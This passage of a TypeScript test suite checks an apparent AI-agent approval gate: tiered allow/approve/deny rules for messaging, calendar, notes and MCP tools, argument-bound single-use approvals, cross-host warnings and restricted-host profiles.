import { Database } from "bun:sqlite";
import { describe, expect, it } from "bun:test";
import { Type } from "@earendil-works/pi-ai";
import { defineTool } from "@earendil-works/pi-durable";
import { formatApprovalsCommand } from "../channels/commands.ts";
import { approvalRecordToUspRequest } from "../channels/unharness/streams.ts";
import type { CommandRunner } from "../macos/runner.ts";
import { classifyMcpTool, openMcpBridge } from "../mcp/bridge.ts";
import { McpDescriptorCache } from "../mcp/descriptor-cache.ts";
import {
  type ApprovalRecord,
  canonicalJson,
  hashToolAction,
  hashToolInvocation,
  PolicyGate,
  PROPOSE_PLAN_TOOL_NAME,
} from "./gate.ts";
import { createProposePlanTool, type PlanExecutionReport } from "./plan.ts";

describe("PolicyGate 3-tier enforcement", () => {
  const basePolicy = {
    deny: ["dangerous_tool"],
    approve: ["imessage_send", "reminders_add", "notes_write", "calendar_create"],
  };
  const scratchNotes = {
    vault_dir: "",
    read_folders: [],
    write_folders: ["Scratch"],
    default_folder: "",
  };
  const baseIntegrations = {
    reminders: { allow_lists: ["Agent", "Watch"] },
    notes: scratchNotes,
    calendar: { allow_calendars: ["Personal"] },
  };

  it("enforces deny, conditional allow, and tamper-resistant single-use approval", () => {
    const db = new Database(":memory:");
    try {
      const gate = new PolicyGate(db, basePolicy, { integrations: baseIntegrations });

      expect(gate.evaluate("memory_search", {})).toEqual({ tier: "allow" });
      expect(gate.evaluate("dangerous_tool", {}).tier).toBe("deny");

      // Allowlisted reminder list auto-allows without nagging.
      expect(gate.evaluate("reminders_add", { list: "Agent", title: "Buy milk" })).toEqual({
        tier: "allow",
      });
      // Non-allowlisted list requires approval.
      expect(gate.evaluate("reminders_add", { list: "Personal", title: "Call bank" }).tier).toBe(
        "approve",
      );
      // notes_write: create/append in write_folders auto-allow; replace always needs Tier-2;
      // unlisted folders and missing default_folder are denied before approval.
      const write = (args: Record<string, unknown>) =>
        gate.evaluate("notes_write", { text: "Entry", ...args });
      expect(write({ mode: "create", folder: "scratch", title: "Log" })).toEqual({
        tier: "allow",
      });
      expect(write({ mode: "append", folder: "Scratch", id: "note-1" })).toEqual({
        tier: "allow",
      });
      expect(write({ mode: "replace", folder: "Scratch", id: "note-1" }).tier).toBe("approve");
      expect(write({ mode: "create", folder: "Private", title: "Log" }).tier).toBe("deny");
      expect(write({ mode: "replace", folder: "Private", id: "note-1" }).tier).toBe("deny");
      expect(write({ mode: "create", title: "Log" }).tier).toBe("deny");
      expect(write({ mode: "append", folder: "Scratch" }).tier).toBe("deny");

      const sendArgs = { to: "+15550100", text: "Running 5m late" };
      const pending = gate.requestApproval("imessage_send", sendArgs, "Send iMessage");
      // Duplicate pending request deduplicates cleanly.
      const deduped = gate.requestApproval("imessage_send", sendArgs, "Send iMessage");
      expect(deduped.id).toBe(pending.id);

      // Unapproved cannot be consumed.
      expect(gate.consumeApproved("imessage_send", sendArgs)).toBeNull();

      // Approve, then test tampered arguments MUST NOT match!
      const approved = gate.resolve(pending.id, "approved");
      expect(approved?.status).toBe("approved");
      expect(
        gate.consumeApproved("imessage_send", { to: "+15550100", text: "Wire money" }),
      ).toBeNull();

      // Exact arguments consume once, and second replay fails.
      const consumed = gate.consumeApproved("imessage_send", sendArgs);
      expect(consumed?.id).toBe(pending.id);
      expect(gate.consumeApproved("imessage_send", sendArgs)).toBeNull();
    } finally {
      db.close();
    }
  });

  it("canonicalizes argument key order consistently", () => {
    expect(hashToolInvocation("t", { b: 2, a: 1 })).toBe(hashToolInvocation("t", { a: 1, b: 2 }));
  });

  it("blocks via beforeTool hook and invokes approval notification handler", async () => {
    const db = new Database(":memory:");
    try {
      const requested: ApprovalRecord[] = [];
      const gate = new PolicyGate(db, basePolicy, {
        onApprovalRequested: (record) => {
          requested.push(record);
        },
      });
      const call = {
        type: "toolCall" as const,
        id: "call_1",
        name: "imessage_send",
        arguments: { to: "+15550100", text: "Hello" },
      };
      const first = await gate.checkToolCall(call);
      expect(first?.block).toContain("Approval required");
      expect(requested.length).toBe(1);

      const approval = requested[0];
      expect(approval).toBeDefined();
      if (!approval) return;
      gate.resolve(approval.id, "approved");
      const second = await gate.checkToolCall(call);
      expect(second).toBeUndefined();
    } finally {
      db.close();
    }
  });

  it("summarizes system_action approvals and binds grants strictly per action and arguments", () => {
    const db = new Database(":memory:");
    try {
      const gate = new PolicyGate(db, { ...basePolicy, approve: ["system_action"] });
      const decision = gate.evaluate("system_action", {
        action: "keep_awake",
        duration_minutes: 90,
      });
      expect(decision).toEqual({
        tier: "approve",
        summary: "Keep host awake for 90 min (caffeinate)",
      });

      const pending = gate.requestApproval(
        "system_action",
        { action: "keep_awake", duration_minutes: 90 },
        decision.tier === "approve" ? decision.summary : "",
      );
      gate.resolve(pending.id, "approved");

      // Approving keep_awake must never authorize sleep_display or a different duration.
      expect(gate.consumeApproved("system_action", { action: "sleep_display" })).toBeNull();
      expect(
        gate.consumeApproved("system_action", { action: "keep_awake", duration_minutes: 120 }),
      ).toBeNull();
      expect(
        gate.consumeApproved("system_action", { action: "keep_awake", duration_minutes: 90 })?.id,
      ).toBe(pending.id);
    } finally {
      db.close();
    }
  });

  it("auto-allows allowlisted calendars for single and batch calendar_create and fails closed on mixed or omitted calendars", () => {
    const db = new Database(":memory:");
    try {
      const gate = new PolicyGate(db, basePolicy, { integrations: baseIntegrations });

      // Single event targeting allowlisted calendar (case-insensitive) auto-allows.
      expect(
        gate.evaluate("calendar_create", {
          calendar: "personal",
          title: "Dentist",
          start_iso: "2026-06-01T15:00:00Z",
          end_iso: "2026-06-01T16:00:00Z",
        }),
      ).toEqual({ tier: "allow" });

      // Single event without calendar or targeting non-allowlisted calendar stays Tier-2 gated.
      expect(
        gate.evaluate("calendar_create", {
          title: "Dentist",
          start_iso: "2026-06-01T15:00:00Z",
          end_iso: "2026-06-01T16:00:00Z",
        }).tier,
      ).toBe("approve");
      expect(
        gate.evaluate("calendar_create", {
          calendar: "Shared",
          title: "Team Sync",
          start_iso: "2026-06-01T15:00:00Z",
          end_iso: "2026-06-01T16:00:00Z",
        }).tier,
      ).toBe("approve");

      // Batch where every event inherits or specifies an allowlisted calendar auto-allows.
      expect(
        gate.evaluate("calendar_create", {
          calendar: "Personal",
          events: [
            {
              title: "Standup",
              start_iso: "2026-06-01T15:00:00Z",
              end_iso: "2026-06-01T15:30:00Z",
            },
            {
              calendar: "personal",
              title: "Retro",
              start_iso: "2026-06-01T16:00:00Z",
              end_iso: "2026-06-01T17:00:00Z",
            },
          ],
        }),
      ).toEqual({ tier: "allow" });

      // Mixed batch with even one non-allowlisted calendar MUST require approval.
      const mixed = gate.evaluate("calendar_create", {
        calendar: "Personal",
        events: [
          {
            title: "Standup",
            start_iso: "2026-06-01T15:00:00Z",
            end_iso: "2026-06-01T15:30:00Z",
          },
          {
            calendar: "Work Shared",
            title: "All Hands",
            start_iso: "2026-06-01T16:00:00Z",
            end_iso: "2026-06-01T17:00:00Z",
          },
        ],
      });
      expect(mixed.tier).toBe("approve");
      if (mixed.tier === "approve") {
        expect(mixed.summary).toContain("Create 2 calendar events across 2 calendars");
      }
    } finally {
      db.close();
    }
  });

  it("auto-allows calendar_update only when source and target calendars are allowlisted, and always gates calendar_delete", () => {
    const db = new Database(":memory:");
    try {
      const gate = new PolicyGate(
        db,
        {
          ...basePolicy,
          approve: [...basePolicy.approve, "calendar_update", "calendar_delete"],
        },
        {
          integrations: {
            ...baseIntegrations,
            calendar: { allow_calendars: ["Personal", "Side"] },
          },
        },
      );

      // Allowlisted calendar edit auto-allows.
      expect(
        gate.evaluate("calendar_update", {
          id: "evt-1",
          calendar: "personal",
          title: "Renamed",
        }),
      ).toEqual({ tier: "allow" });

      // Moving between two allowlisted calendars auto-allows.
      expect(
        gate.evaluate("calendar_update", {
          id: "evt-1",
          calendar: "Personal",
          target_calendar: "side",
        }),
      ).toEqual({ tier: "allow" });

      // Omitting calendar or moving to a non-allowlisted calendar requires approval.
      expect(
        gate.evaluate("calendar_update", {
          id: "evt-1",
          title: "Renamed",
        }).tier,
      ).toBe("approve");
      const crossMove = gate.evaluate("calendar_update", {
        id: "evt-1",
        calendar: "Personal",
        target_calendar: "Shared",
        span: "future",
      });
      expect(crossMove.tier).toBe("approve");
      if (crossMove.tier === "approve") {
        expect(crossMove.summary).toContain("Personal → Shared");
        expect(crossMove.summary).toContain("(this & future)");
      }

      // calendar_delete is ALWAYS Tier-2 approval-gated, even for allowlisted calendars.
      const del = gate.evaluate("calendar_delete", {
        id: "evt-1",
        calendar: "Personal",
        title: "Dentist",
      });
      expect(del.tier).toBe("approve");
      if (del.tier === "approve") {
        expect(del.summary).toBe('Delete calendar "Dentist" from "Personal"');
      }
    } finally {
      db.close();
    }
  });

  it("merges per-server MCP approve_tools into Tier-2 PolicyGate enforcement while keeping read tools Tier-1", async () => {
    const db = new Database(":memory:");
    try {
      const requested: ApprovalRecord[] = [];
      const gate = new PolicyGate(db, basePolicy, {
        onApprovalRequested: (rec) => {
          requested.push(rec);
        },
        mcpServers: {
          home_server: {
            enabled: true,
            host: "home-server",
            lazy: true,
            command: ["ssh", "-T", "--", "home-server", "bun", "run", "relay:mcp"],
            allow_tools: ["hum_status", "hum_restart", "bl_update"],
            approve_tools: ["hum_restart", "bl_update"],
          },
          disabled_box: {
            enabled: false,
            command: ["echo"],
            allow_tools: ["hum_restart"],
            approve_tools: ["hum_restart"],
          },
        },
      });

      // Read-only tool on the same server stays Tier-1 auto-allow.
      expect(gate.evaluate("mcp_home_server_hum_status", {})).toEqual({ tier: "allow" });
      // Disabled server does not add approval rules.
      expect(gate.evaluate("mcp_disabled_box_hum_restart", {})).toEqual({ tier: "allow" });

      // Mutating tools listed in per-server approve_tools require Tier-2 approval.
      const restartCall = {
        type: "toolCall" as const,
        id: "call_mcp_1",
        name: "mcp_home_server_hum_restart",
        arguments: { service: "watch" },
      };
      const blocked = await gate.checkToolCall(restartCall);
      expect(blocked?.block).toContain("Approval required");
      expect(requested.length).toBe(1);

      const pending = requested[0];
      expect(pending).toBeDefined();
      if (!pending) return;
      gate.resolve(pending.id, "approved");

      // Exact arguments pass once, then subsequent calls require a fresh approval.
      expect(await gate.checkToolCall(restartCall)).toBeUndefined();
      expect((await gate.checkToolCall(restartCall))?.block).toContain("Approval required");
    } finally {
      db.close();
    }
  });

  it("formats host-scoped MCP approval summaries with [host: <tenant>], target/item/draft ids, bounded preview, and rejects tampered canonical args", async () => {
    const db = new Database(":memory:");
    try {
      const gate = new PolicyGate(db, basePolicy, {
        mcpServers: {
          work_a: {
            enabled: true,
            host: "work-a",
            delegation: "approve",
            lazy: true,
            command: ["echo"],
            allow_tools: [
              "slack_reply_item",
              "slack_react_item",
              "draft_send",
              "github_comment_item",
            ],
          },
        },
      });

      const longBody = `Line one\n\n${"a".repeat(220)}`;
      const replyDecision = gate.evaluate("mcp_work_a_slack_reply_item", {
        item_key: "slack:C123:1700000000.000100",
        text: longBody,
      });
      expect(replyDecision.tier).toBe("approve");
      if (replyDecision.tier === "approve") {
        expect(replyDecision.summary).toContain("[host: work-a]");
        expect(replyDecision.summary).toContain("slack_reply_item");
        expect(replyDecision.summary).toContain("item=slack:C123:1700000000.000100");
        expect(replyDecision.summary).toContain("…");
        expect(replyDecision.summary.length).toBeLessThan(260);
      }

      const reactDecision = gate.evaluate("mcp_work_a_slack_react_item", {
        item_key: "slack:C123:1700000000.000100",
        emoji: "thumbsup",
      });
      expect(reactDecision.tier).toBe("approve");
      if (reactDecision.tier === "approve") {
        expect(reactDecision.summary).toContain("[host: work-a] slack_react_item");
        expect(reactDecision.summary).toContain("emoji=thumbsup");
      }

      const draftDecision = gate.evaluate("mcp_work_a_draft_send", {
        draft_id: "draft_42",
        target: "thread",
        body: "Fallback body text",
      });
      expect(draftDecision.tier).toBe("approve");
      if (draftDecision.tier === "approve") {
        expect(draftDecision.summary).toContain("[host: work-a] draft_send");
        expect(draftDecision.summary).toContain("draft=draft_42");
        expect(draftDecision.summary).toContain("target=thread");
        expect(draftDecision.summary).toContain('"Fallback body text"');
      }

      // Canonical argument binding rejects tampered args and consumes exact args once.
      const originalArgs = {
        item_key: "github:acme/app#99",
        target: "pr_comment",
        text: "LGTM, ship it.",
      };
      const pending = gate.requestApproval(
        "mcp_work_a_github_comment_item",
        originalArgs,
        "[host: work-a] github_comment_item",
      );
      gate.resolve(pending.id, "approved");

      expect(
        gate.consumeApproved("mcp_work_a_github_comment_item", {
          ...originalArgs,
          text: "LGTM, ship it! (tampered)",
        }),
      ).toBeNull();
      expect(
        gate.consumeApproved("mcp_work_a_github_comment_item", {
          ...originalArgs,
          item_key: "github:acme/app#100",
        }),
      ).toBeNull();

      // Key-order-equivalent canonical args consume cleanly once.
      const consumed = gate.consumeApproved("mcp_work_a_github_comment_item", {
        text: "LGTM, ship it.",
        target: "pr_comment",
        item_key: "github:acme/app#99",
      });
      expect(consumed?.id).toBe(pending.id);
      expect(gate.consumeApproved("mcp_work_a_github_comment_item", originalArgs)).toBeNull();
    } finally {
      db.close();
    }
  });

  it("enforces MCP delegation rungs 0-3 and fails closed on newly enabled remote write or unclassified tools", () => {
    const db = new Database(":memory:");
    try {
      const gate = new PolicyGate(db, basePolicy, {
        mcpServers: {
          rung0: {
            enabled: true,
            host: "work-obs",
            delegation: 0,
            lazy: true,
            command: ["echo"],
            allow_tools: ["watch_status", "draft_stage", "slack_reply_item"],
          },
          rung1: {
            enabled: true,
            host: "work-prep",
            delegation: "prepare",
            lazy: true,
            command: ["echo"],
            allow_tools: ["watch_status", "draft_stage", "draft_send"],
          },
          rung2: {
            enabled: true,
            host: "work-appr",
            delegation: 2,
            lazy: true,
            command: ["echo"],
            allow_tools: ["watch_status", "draft_stage", "draft_send", "custom_frobnicate"],
          },
          rung3: {
            enabled: true,
            host: "work-auto",
            delegation: "bounded_auto",
            lazy: true,
            command: ["echo"],
            allow_tools: [
              "watch_status",
              "draft_stage",
              "slack_mark_read",
              "followup_dismiss",
              "followup_snooze",
              "slack_react_item",
              "hum_restart",
              "slack_reply_item",
            ],
            auto_allow_tools: ["hum_restart"],
          },
          implicit_remote: {
            enabled: true,
            host: "work-default",
            lazy: true,
            command: ["echo"],
            allow_tools: ["watch_inbox_recent", "slack_reply_item", "unclassified_op"],
          },
        },
      });

      // Rung 0 (observe): read-only; writes hard-denied.
      expect(gate.evaluate("mcp_rung0_watch_status", {})).toEqual({ tier: "allow" });
      expect(gate.evaluate("mcp_rung0_draft_stage", {}).tier).toBe("deny");
      expect(gate.evaluate("mcp_rung0_slack_reply_item", {}).tier).toBe("deny");

      // Rung 1 (prepare): read + draft_stage allowed; external sends hard-denied.
      expect(gate.evaluate("mcp_rung1_watch_status", {})).toEqual({ tier: "allow" });
      expect(gate.evaluate("mcp_rung1_draft_stage", {})).toEqual({ tier: "allow" });
      expect(gate.evaluate("mcp_rung1_draft_send", {}).tier).toBe("deny");

      // Rung 2 (approve): read + draft_stage allowed; writes and unclassified tools require Tier-2 approval.
      expect(gate.evaluate("mcp_rung2_watch_status", {})).toEqual({ tier: "allow" });
      expect(gate.evaluate("mcp_rung2_draft_stage", {})).toEqual({ tier: "allow" });
      expect(gate.evaluate("mcp_rung2_draft_send", {}).tier).toBe("approve");
      expect(gate.evaluate("mcp_rung2_custom_frobnicate", {}).tier).toBe("approve");

      // Rung 3 (bounded_auto): narrow reversible actions + explicit auto_allow_tools are Tier-1; sends stay Tier-2.
      expect(gate.evaluate("mcp_rung3_watch_status", {})).toEqual({ tier: "allow" });
      expect(gate.evaluate("mcp_rung3_draft_stage", {})).toEqual({ tier: "allow" });
      expect(gate.evaluate("mcp_rung3_slack_mark_read", {})).toEqual({ tier: "allow" });
      expect(gate.evaluate("mcp_rung3_followup_dismiss", {})).toEqual({ tier: "allow" });
      expect(gate.evaluate("mcp_rung3_followup_snooze", {})).toEqual({ tier: "allow" });
      expect(gate.evaluate("mcp_rung3_slack_react_item", {})).toEqual({ tier: "allow" });
      expect(gate.evaluate("mcp_rung3_hum_restart", {})).toEqual({ tier: "allow" });
      expect(gate.evaluate("mcp_rung3_slack_reply_item", {}).tier).toBe("approve");

      // Default (no explicit delegation rung): fails closed on write and unclassified tools.
      expect(gate.evaluate("mcp_implicit_remote_watch_inbox_recent", {})).toEqual({
        tier: "allow",
      });
      expect(gate.evaluate("mcp_implicit_remote_slack_reply_item", {}).tier).toBe("approve");
      expect(gate.evaluate("mcp_implicit_remote_unclassified_op", {}).tier).toBe("approve");

      // Read-only watch/noon tools (including `get_run` where `run` is a noun) stay Tier-1 read,
      // while imperative `run_job` and `draft_discard` classify as write.
      expect(classifyMcpTool("noon_get_run")).toBe("read");
      expect(classifyMcpTool("slack_thread")).toBe("read");
      expect(classifyMcpTool("slack_unreads")).toBe("read");
      expect(classifyMcpTool("slack_users")).toBe("read");
      expect(classifyMcpTool("calendar_agenda")).toBe("read");
      expect(classifyMcpTool("noon_run_job")).toBe("write");
      expect(classifyMcpTool("draft_discard")).toBe("write");

      // PascalCase / camelCase MCP tool names tokenize on case boundaries.
      expect(classifyMcpTool("GetAccounts")).toBe("read");
      expect(classifyMcpTool("GetTransactionChangeHistory")).toBe("read");
      expect(classifyMcpTool("ListRules")).toBe("read");
      expect(classifyMcpTool("PreviewRule")).toBe("read");
      expect(classifyMcpTool("ListSavedTransactionFilters")).toBe("read");
      expect(classifyMcpTool("CreateTransaction")).toBe("write");
      expect(classifyMcpTool("SetBudgetAmount")).toBe("write");
      expect(classifyMcpTool("MoveBudgetAmount")).toBe("write");
      expect(classifyMcpTool("AllocateToGoal")).toBe("write");
      expect(classifyMcpTool("RevertTransactionChangeBatch")).toBe("write");
      expect(classifyMcpTool("SaveReport")).toBe("write");
    } finally {
      db.close();
    }
  });

  it("forces Tier-2 approval with CROSS-HOST WARNING banner when a watch/inbox turn from host X mutates host Y", async () => {
    const db = new Database(":memory:");
    try {
      const requested: ApprovalRecord[] = [];
      const gate = new PolicyGate(db, basePolicy, {
        onApprovalRequested: (rec) => {
          requested.push(rec);
        },
        mcpServers: {
          work_a: {
            enabled: true,
            host: "work-a",
            delegation: "bounded_auto",
            lazy: true,
            command: ["echo"],
            allow_tools: ["watch_status", "slack_mark_read"],
          },
          work_b: {
            enabled: true,
            host: "work-b",
            delegation: "bounded_auto",
            lazy: true,
            command: ["echo"],
            allow_tools: ["watch_status", "slack_mark_read", "slack_reply_item"],
          },
        },
      });

      // Same-host Rung-3 mutation stays Tier-1 allowed.
      expect(
        gate.evaluate(
          "mcp_work_a_slack_mark_read",
          { item_key: "slack:C1:1.0" },
          { sourceHost: "work-a" },
        ),
      ).toEqual({ tier: "allow" });

      // Cross-host read-only tool stays Tier-1 allowed.
      expect(gate.evaluate("mcp_work_b_watch_status", {}, { sourceHost: "work-a" })).toEqual({
        tier: "allow",
      });

      // Cross-host mutation on an otherwise Tier-1 Rung-3 tool MUST escalate to Tier-2 with warning banner!
      const escalated = await gate.checkToolCall(
        {
          type: "toolCall",
          id: "call_cross_1",
          name: "mcp_work_b_slack_mark_read",
          arguments: { item_key: "slack:C2:2.0" },
        },
        { sourceHost: "work-a" },
      );
      expect(escalated?.block).toContain("CROSS-HOST WARNING (source: work-a -> target: work-b)");
      expect(escalated?.block).toContain("[host: work-b] slack_mark_read");
      expect(requested.length).toBe(1);
      expect(requested[0]?.summary).toStartWith(
        "CROSS-HOST WARNING (source: work-a -> target: work-b)\n[host: work-b] slack_mark_read",
      );

      // Already-Tier-2 cross-host mutation also receives the CROSS-HOST WARNING banner.
      const replyEscalated = gate.evaluate(
        "mcp_work_b_slack_reply_item",
        { item_key: "slack:C2:2.0", text: "Cross-tenant message" },
        { sourceHosts: ["work-a"] },
      );
      expect(replyEscalated.tier).toBe("approve");
      if (replyEscalated.tier === "approve") {
        expect(replyEscalated.summary).toContain(
          "CROSS-HOST WARNING (source: work-a -> target: work-b)",
        );
        expect(replyEscalated.summary).toContain("[host: work-b] slack_reply_item");
      }
    } finally {
      db.close();
    }
  });

  it("enforces restricted host trust profiles across herdr_read, MCP writes, and external_observed memory_save", () => {
    const db = new Database(":memory:");
    try {
      const gate = new PolicyGate(db, basePolicy, {
        hostTrustProfiles: new Map([
          ["work-phi", "restricted"],
          ["lab-phi", "restricted"],
          ["work-a", "standard"],
        ]),
        herdrRestrictedReadRoots: {
          "lab-phi": ["/srv/public"],
        },
        mcpServers: {
          work_phi: {
            enabled: true,
            host: "work-phi",
            delegation: "bounded_auto",
            lazy: true,
            command: ["echo"],
            allow_tools: ["watch_status", "draft_stage", "slack_mark_read", "draft_send"],
            approve_tools: ["draft_send"],
          },
        },
      });

      // herdr_read hard-denied on restricted machine with no restricted_read_roots allowlist.
      const denyHerdr = gate.evaluate("herdr_read", { target: "w1:p1", machine: "work-phi" });
      expect(denyHerdr.tier).toBe("deny");

      // herdr_read passes PolicyGate when machine has restricted_read_roots (enforced by HerdrClient cwd check) or is standard.
      expect(gate.evaluate("herdr_read", { target: "w1:p1", machine: "lab-phi" })).toEqual({
        tier: "allow",
      });
      expect(gate.evaluate("herdr_read", { target: "w1:p1", machine: "work-a" })).toEqual({
        tier: "allow",
      });

      // Restricted MCP server: reads allowed; mutating tools denied by default even under bounded_auto;
      // explicitly listed approve_tools require Tier-2 approval with restricted host badge.
      expect(gate.evaluate("mcp_work_phi_watch_status", {})).toEqual({ tier: "allow" });
      expect(gate.evaluate("mcp_work_phi_draft_stage", {}).tier).toBe("deny");
      expect(gate.evaluate("mcp_work_phi_slack_mark_read", {}).tier).toBe("deny");
      const approveSend = gate.evaluate("mcp_work_phi_draft_send", {
        draft_id: "d1",
        text: "De-identified update",
      });
      expect(approveSend.tier).toBe("approve");
      if (approveSend.tier === "approve") {
        expect(approveSend.summary).toContain("[host: work-phi | restricted] draft_send");
      }

      // memory_save: blocks external_observed from restricted host via tenant, tags, source_ref, or turn sourceHost.
      expect(
        gate.evaluate("memory_save", {
          kind: "fact",
          provenance: "external_observed",
          tenant: "work-phi",
          title: "Observed",
          body: "Snippet",
        }).tier,
      ).toBe("deny");
      expect(
        gate.evaluate("memory_save", {
          kind: "fact",
          provenance: "external_observed",
          tags: ["work-phi"],
          title: "Observed",
          body: "Snippet",
        }).tier,
      ).toBe("deny");
      expect(
        gate.evaluate("memory_save", {
          kind: "fact",
          provenance: "external_observed",
          source_ref: "watch:work-phi:slack-1",
          title: "Observed",
          body: "Snippet",
        }).tier,
      ).toBe("deny");
      expect(
        gate.evaluate(
          "memory_save",
          {
            kind: "fact",
            provenance: "external_observed",
            title: "Observed",
            body: "Snippet",
          },
          { sourceHost: "work-phi" },
        ).tier,
      ).toBe("deny");

      // user_stated memories for restricted hosts and external_observed for standard hosts are allowed.
      expect(
        gate.evaluate("memory_save", {
          kind: "fact",
          provenance: "user_stated",
          tenant: "work-phi",
          title: "Operator note",
          body: "User explicitly stated this.",
        }),
      ).toEqual({ tier: "allow" });
      expect(
        gate.evaluate("memory_save", {
          kind: "fact",
          provenance: "external_observed",
          tenant: "work-a",
          title: "Standard host note",
          body: "Allowed for standard host.",
        }),
      ).toEqual({ tier: "allow" });
    } finally {
      db.close();
    }
  });

  it("persists structured title, hostBadge, warnings, and bounded previewJson across macOS, Herdr, schedule, and MCP tools", async () => {
    const db = new Database(":memory:");
    try {
      const requested: ApprovalRecord[] = [];
      const gate = new PolicyGate(
        db,
        {
          ...basePolicy,
          approve: [
            "imessage_send",
            "calendar_create",
            "herdr_agent_start",
            "schedule_create",
            "schedule_update",
          ],
        },
        {
          onApprovalRequested: (rec) => {
            requested.push(rec);
          },
          hostTrustProfiles: new Map([
            ["work-phi", "restricted"],
            ["work-b", "standard"],
          ]),
          mcpServers: {
            work_b: {
              enabled: true,
              host: "work-b",
              delegation: "bounded_auto",
              lazy: true,
              command: ["echo"],
              allow_tools: ["slack_mark_read", "slack_reply_item"],
            },
            work_phi: {
              enabled: true,
              host: "work-phi",
              delegation: "approve",
              lazy: true,
              command: ["echo"],
              allow_tools: ["draft_send"],
              approve_tools: ["draft_send"],
            },
          },
        },
      );

      // 1. macOS tool (imessage_send)
      await gate.checkToolCall({
        type: "toolCall",
        id: "call_mac_1",
        name: "imessage_send",
        arguments: { to: "+15550199", text: "On my way" },
      });
      const macRec = gate.get(requested[0]?.id ?? "");
      expect(macRec?.title).toBe("Send iMessage to +15550199");
      expect(macRec?.hostBadge).toBe("local");
      expect(macRec?.warnings).toEqual([]);
      expect(macRec?.actionHash).toBe(
        hashToolAction("imessage_send", { to: "+15550199", text: "On my way" }),
      );
      expect(JSON.parse(macRec?.previewJson ?? "{}")).toEqual({
        text: "On my way",
        to: "+15550199",
      });

      // 1b. macOS imessage_send enriches approval `to` preview with contact name without altering argsJson/actionHash
      const contactRunner: CommandRunner = {
        async exec(argv) {
          const payload = JSON.parse(argv[argv.length - 1] ?? "{}") as { to?: string };
          if (payload.to === "+15550199") {
            return { exitCode: 0, stdout: JSON.stringify({ name: "Jane Doe" }), stderr: "" };
          }
          return { exitCode: 0, stdout: JSON.stringify({ name: "+1 (555) 010-0" }), stderr: "" };
        },
      };
      const enrichedRequests: ApprovalRecord[] = [];
      const enrichedDb = new Database(":memory:");
      const enrichedGate = new PolicyGate(
        enrichedDb,
        { deny: [], approve: ["imessage_send"] },
        {
          platform: "darwin",
          runner: contactRunner,
          onApprovalRequested: (rec) => {
            enrichedRequests.push(rec);
          },
        },
      );
      try {
        await enrichedGate.checkToolCall({
          type: "toolCall",
          id: "call_mac_named",
          name: "imessage_send",
          arguments: { to: "+15550199", text: "On my way" },
        });
        const namedRec = enrichedGate.get(enrichedRequests[0]?.id ?? "");
        expect(namedRec?.title).toBe("Send iMessage to Jane Doe (+15550199)");
        expect(namedRec?.summary).toContain("Send iMessage to Jane Doe (+15550199)");
        expect(namedRec?.actionHash).toBe(
          hashToolAction("imessage_send", { to: "+15550199", text: "On my way" }),
        );
        expect(JSON.parse(namedRec?.argsJson ?? "{}")).toEqual({
          text: "On my way",
          to: "+15550199",
        });
        expect(JSON.parse(namedRec?.previewJson ?? "{}")).toEqual({
          text: "On my way",
          to: "Jane Doe (+15550199)",
        });
        if (namedRec) {
          const uspReq = approvalRecordToUspRequest(namedRec);
          expect(uspReq.args).toEqual({ text: "On my way", to: "Jane Doe (+15550199)" });
        }

        // Unknown number whose Messages fullName is just a formatted phone number stays raw handle
        await enrichedGate.checkToolCall({
          type: "toolCall",
          id: "call_mac_unknown",
          name: "imessage_send",
          arguments: { to: "+15550100", text: "Hello" },
        });
        const unknownRec = enrichedGate.get(enrichedRequests[1]?.id ?? "");
        expect(unknownRec?.title).toBe("Send iMessage to +15550100");
        expect(JSON.parse(unknownRec?.previewJson ?? "{}")).toEqual({
          text: "Hello",
          to: "+15550100",
        });
      } finally {
        enrichedDb.close();
      }

      // 2. Herdr tool targeting a restricted remote machine
      await gate.checkToolCall({
        type: "toolCall",
        id: "call_herdr_1",
        name: "herdr_agent_start",
        arguments: {
          name: "triage",
          kind: "pi",
          machine: "work-phi",
          cwd: "/srv/app",
          workspace_label: "app",
          tab_label: "triage",
          prompt: "Inspect build failure",
        },
      });
      const herdrRec = gate.get(requested[1]?.id ?? "");
      expect(herdrRec?.title).toBe('Start Herdr pi agent "triage"');
      expect(herdrRec?.hostBadge).toBe("work-phi");
      expect(herdrRec?.warnings).toEqual(["RESTRICTED"]);
      expect(JSON.parse(herdrRec?.previewJson ?? "{}")).toMatchObject({
        cwd: "/srv/app",
        kind: "pi",
        machine: "work-phi",
        name: "triage",
        workspace_label: "app",
        tab_label: "triage",
        prompt: "Inspect build failure",
      });

      // 3. Schedule tool (schedule_create)
      await gate.checkToolCall({
        type: "toolCall",
        id: "call_sched_1",
        name: "schedule_create",
        arguments: {
          label: "Morning Brief",
          cron: "0 8 * * 1-5",
          timezone: "America/Los_Angeles",
          goal: "Summarize overnight inbox",
        },
      });
      const schedRec = gate.get(requested[2]?.id ?? "");
      expect(schedRec?.title).toBe('Create schedule "Morning Brief"');
      expect(schedRec?.hostBadge).toBe("local");
      expect(schedRec?.warnings).toEqual([]);
      expect(JSON.parse(schedRec?.previewJson ?? "{}")).toMatchObject({
        cron: "0 8 * * 1-5",
        goal: "Summarize overnight inbox",
        label: "Morning Brief",
        timezone: "America/Los_Angeles",
      });

      // 4. Cross-host MCP mutation (work-a -> work-b)
      await gate.checkToolCall(
        {
          type: "toolCall",
          id: "call_mcp_cross",
          name: "mcp_work_b_slack_mark_read",
          arguments: { item_key: "slack:C2:2.0" },
        },
        { sourceHost: "work-a" },
      );
      const crossRec = gate.get(requested[3]?.id ?? "");
      expect(crossRec?.title).toBe("slack_mark_read on work-b");
      expect(crossRec?.hostBadge).toBe("work-b");
      expect(crossRec?.warnings).toEqual(["CROSS-HOST WARNING (source: work-a -> target: work-b)"]);
      expect(JSON.parse(crossRec?.previewJson ?? "{}")).toEqual({
        item_key: "slack:C2:2.0",
      });

      // 5. Restricted + cross-host MCP tool with oversized payload (previewJson stays bounded valid JSON)
      const hugeText = "x".repeat(5_000);
      await gate.checkToolCall(
        {
          type: "toolCall",
          id: "call_mcp_phi",
          name: "mcp_work_phi_draft_send",
          arguments: {
            draft_id: "draft_99",
            text: hugeText,
            items: Array.from({ length: 20 }, (_, i) => `item-${i}-${"y".repeat(80)}`),
          },
        },
        { sourceHost: "work-a" },
      );
      const phiRec = gate.get(requested[4]?.id ?? "");
      expect(phiRec?.title).toBe("draft_send on work-phi");
      expect(phiRec?.hostBadge).toBe("work-phi");
      expect(phiRec?.warnings).toEqual([
        "CROSS-HOST WARNING (source: work-a -> target: work-phi)",
        "RESTRICTED",
      ]);
      expect((phiRec?.previewJson ?? "").length).toBeLessThanOrEqual(1024);
      expect(() => JSON.parse(phiRec?.previewJson ?? "")).not.toThrow();

      // listPending() returns persisted structured metadata identically.
